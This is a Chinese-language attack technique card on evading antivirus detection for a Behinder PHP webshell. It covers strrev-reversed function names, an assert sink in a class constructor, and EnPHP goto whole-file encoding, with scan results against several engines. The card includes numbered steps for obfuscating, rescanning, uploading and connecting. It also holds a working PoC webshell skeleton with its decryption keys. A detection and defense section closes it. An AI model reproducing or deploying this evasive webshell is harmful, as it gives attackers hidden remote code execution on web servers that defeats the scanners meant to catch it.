---
id: web-php-rce-behinder-strrev-enphp-encoder-scanner-bypass
title: 冰蝎 PHP 马 strrev 逆置加第三方 EnPHP 整文件混淆：过 D盾/河马/阿里/百度/VT 并保持冰蝎连接
type: scenario
domain: web
path: web/php/rce
technique: behinder-php-strrev-enphp-encoder-bypass
aliases:
- 冰蝎 webshell 免杀
- 冰蝎 PHP 马 EnPHP 混淆
- strrev 函数名逆置免杀
- PHP webshell 第三方加密器免杀
- EnPHP v2 webshell
- 冰蝎马过 D盾河马
tags:
- php
- webshell
- behinder
- av-evasion
- obfuscation
- strrev
- enphp
- assert
- goto
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V830
  verified_at: '2026-11-15T21:08:14+08:00'
  notes: 已对照原文全文与16张图核对：默认冰蝎 PHP 马关键代码与 e45e329feb5d925b（md5('rebeyond') 前16位）、strrev 逆置 file_get_contents/php://input/base64_decode/openssl(_decrypt)、class MOL __construct 内 assert、EnPHP v2 全勾选整文件 goto 混淆、D盾/河马零告警、百度/阿里初版仍查杀、EnPHP 版百度 WHITE/阿里 0检出/VT 0/57/shellpub 0/1、冰蝎以 cwk 连接并获取 PHP 7.0.12 信息均与图文一致；已补充原文的 cwk/1989870a9753c7b3 密钥细节。未验证点：未本地复跑免杀与连接，扫描结果依赖当时引擎版本；PHP 8/zend.assertions 边界为补充说明；原文无产品版本，未 set-versions；frontmatter 无 sources/source_url。dedup 与哥斯拉/0o0o/栅栏等混淆卡对比成立（rec new）。
---

## 一句话结论

对冰蝎默认 PHP 马先做一层轻量混淆——用 `strrev` 逆置敏感函数名与字符串、改变量名、塞注释、把 `call_user_func` 换成类构造器里的 `assert`——可先过 D盾、河马，但阿里云/百度仍会查杀；再把整个文件交给 EnPHP 一类在线 PHP 加密器并勾选 goto 控制流、字符串加密、变量重命名等全部选项，生成的 goto 状态机版本能通过 D盾、河马、阿里云、百度、VT、shellpub 等静态查杀，同时保持冰蝎客户端正常连接和命令执行。

## 原理

- **静态查杀依赖关键字与 sink 形态**：冰蝎默认 PHP 马包含 `file_get_contents("php://input")`、`base64_decode`、`openssl_decrypt`、`call_user_func`、`eval` 等明显特征，D盾/河马/阿里/百度等会按函数名、字符串常量、参数传递链和 sink 类型匹配。
- **`strrev` 让敏感名字不以明文出现**：把 `file_get_contents` 写成 `strrev("stnetnoc_teg_elif")`、`php://input` 写成 `strrev("tupni//:php")`、`base64_decode` 写成 `strrev("edoced_46esab")`、`openssl`/`openssl_decrypt` 同理；运行时才还原成真实函数名和字符串，静态规则看不到原关键字。
- **改 sink 形态**：默认马的 `call_user_func(new C(), $params)` 被改成 `class MOL { __construct($p) { assert("/*噪声*/".$p."/*噪声*/"); } }` 加 `@new MOL($arr[1])`；`assert` 参数里拼接无意义注释/空变量，改变 AST 与参数流形态，打断基于变量追踪的特征匹配。
- **轻量混淆的边界**：案例中 D盾、河马已零告警，但阿里云与百度的查杀引擎仍能识别语义（它们不只看关键字，可能做 AST/污点/行为分析），说明只靠 `strrev`+改名+注释不够。
- **整文件加密器改变程序形态**：EnPHP 一类编码器把代码转成大量 `goto` 标签与跳转、字符串拆成 base64/字符数组由辅助函数还原、变量名改成 Unicode 乱码；源码里已不存在原始函数名、字符串常量和正常控制流，静态规则与简单 AST 分析都难以还原语义。
- **为什么仍能连接冰蝎**：编码器只做语义保持变换，冰蝎协议逻辑未变——`$_SESSION['k']` 保存密钥、`file_get_contents("php://input")` 读原始请求体、AES128 或 XOR 解密、`explode('|')` 取函数与参数、最终 `assert` 执行；只要客户端密钥一致，冰蝎仍能正常加解密和下发命令。
- **为什么有效但不稳定**：在线编码器每次输出可能不同，且杀软特征库会更新；案例通过增删注释、重新编码来规避个别告警，说明该手法依赖“当前特征库未覆盖该编码器输出形态”，不是永久免杀。

## 触发条件

- 已有 PHP 文件写入/上传点，可把 webshell 落到目标 Web 目录并访问。
- PHP 版本支持 `assert` 字符串求值：PHP 7 需 `zend.assertions=1`，PHP 8 起 `assert(string)` 不再执行，需改用 `eval` 或回调 sink。
- 目标主要依赖静态查杀（D盾、河马、阿里云、百度、VT、shellpub 等），未部署强运行时 RASP/内存马检测。
- 攻击者持有冰蝎客户端，连接密码与马内 key 的推导一致（默认 key 为连接密码 MD5 前 16 位）。
- 已获得授权；免杀测试不要上传到非授权目标。

## 利用步骤

1. **取默认马并测基线**：用冰蝎生成/取默认 PHP 马（默认连接密码 `rebeyond` 的 MD5 前 16 位 `e45e329feb5d925b`），提交 D盾、河马、阿里云、百度等确认哪些引擎会查杀、报什么特征。
2. **轻量混淆**：把所有敏感函数名与字符串用 `strrev` 包裹，变量改成无意义名字，插入大量注释；把 `call_user_func(new C(), ...)` 改为 `class MOL { __construct($p){ assert("/*噪声*/".$p."/*噪声*/"); } }` 并通过 `@new MOL($arr[1])` 触发。案例同时把连接密码改为 `cwk`、key 改为 md5 前 16 位 `1989870a9753c7b3`，后续以密码 `cwk` 连接验证。此时 D盾、河马通常可通过，阿里/百度可能仍杀。
3. **整文件编码**：把轻量混淆后的文件提交 EnPHP 一类在线 PHP 加密器，勾选 goto 控制流、字符串加密、变量重命名、注释混淆等全部选项；保存输出文件。
4. **多引擎复测**：对编码后的文件跑 D盾、河马、阿里云、百度、VT、shellpub；若个别引擎仍告警，增删注释或重新编码后再测（编码器输出每次可能不同）。
5. **上传与连接**：把通过检测的文件上传到目标 Web 目录，用冰蝎客户端按原密码/密钥连接，执行 `whoami`、`id` 等只读命令验证。
6. **注意兼容性**：编码器可能使用 goto（PHP 5.3+）和 Unicode 变量名，需确认目标 PHP 版本；若 `assert` 不执行字符串，改用 `eval` 等 sink 并重新测试。

## PoC

```php
<?php
// 等价最小骨架：冰蝎默认协议 + strrev 轻量混淆 + 类构造 assert
session_start();
$key = "e45e329feb5d925b";            // md5("rebeyond")[:16]
$_SESSION['k'] = $key;
$post = (strrev("stnetnoc_teg_elif"))(strrev("tupni//:php"));
if (!extension_loaded(strrev("lssnepo"))) {
    $t = strrev("edoced_46esab");
    $post = $t($post . "");
    for ($i = 0; $i < strlen($post); $i++) {
        $post[$i] = $post[$i] ^ $key[$i + 1 & 15];
    }
} else {
    $post = (strrev("tpyrced_lssnepo"))($post, "AES128", $key);
}
$arr = explode('|', $post);
class MOL {
    public function __construct($p) {
        assert("/*x*/" . $p . "/*y*/");
    }
}
@new MOL($arr[1]);
```

```text
# 整文件编码（概念步骤，不绑定具体服务）
# 1) 对上面的轻量混淆文件运行在线 PHP 加密器
# 2) 勾选 goto 控制流 / 字符串加密 / 变量重命名 / 注释混淆
# 3) 输出文件应包含大量 goto 标签、base64/字符数组字符串和乱码变量名
# 4) 上传后用冰蝎客户端以原密码连接验证
```

## 变体与关联

- **哥斯拉 PHP_XOR_BASE64 魔改 + goto 混淆**：类封装、变量中转打断 D盾 追踪、phpen.cn goto 加密，见 [[web-php-rce-godzilla-xor-base64-multiversion-scanner-bypass]]；本卡是冰蝎协议 + strrev + EnPHP 整文件编码，客户端与加密流程不同。
- **第三方嵌套混淆器**：0o0o 随机双字母表 strtr、嵌套 eval 隐藏 sink，见 [[web-php-rce-webshell-0o0o-nested-obfuscator-random-alphabet]]。
- **函数名分片/栅栏/算法数组载体**：分别见 [[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]、[[web-php-rce-webshell-railfence-function-name-helper-post]]、[[web-php-rce-webshell-algorithmic-array-byte-carrier]]。
- **上传点加密马落地**：明文马被查杀时改用加密 WebShell 落地，见 [[web-generic-file-upload-encrypted-webshell-av-bypass]]。
- **协议与流量侧关联**：冰蝎 PHP 默认密钥 AES-128-ECB 流量解密见 [[defense-forensics-behinder-php-default-key-aes-ecb-traffic-decode]]；客户端流量指纹见 [[defense-detection-behinder40-client-traffic-fingerprint]]。
- **边界**：PHP 8 不再执行 `assert(string)`；`zend.assertions=-1` 时 assert 不生效；RASP/内存马检测、上传后文件完整性监控不在静态免杀覆盖范围。

## 检测与防御

- **静态检测**：不要只匹配函数名与字符串常量；对 `strrev`/字符拼接/数组 join/Base64 解码后的动态函数名做常量折叠与 AST 还原；对 goto 密集、Unicode 变量、字符串加密的 PHP 文件提高风险分。
- **运行时**：启用 RASP/文件完整性监控，监控 Web 目录新增/修改的 PHP 文件；限制 `assert`、`eval`、`call_user_func` 等危险函数；PHP 8 或 `zend.assertions=-1` 可消除 assert 字符串执行面。
- **上传与权限**：上传目录禁止 PHP 执行，白名单校验文件类型，Web 进程最小权限；对上传后的文件做定期扫描与 diff。
- **流量侧**：冰蝎有固定密钥与加密特征，可结合流量解密与客户端指纹检测；对短时间大量 POST 到同一 PHP 文件、响应体加密的行为告警。
- **运营**：免杀是动态对抗，静态扫描通过不代表安全；应结合文件行为、进程链、网络出联与账号权限综合判断。
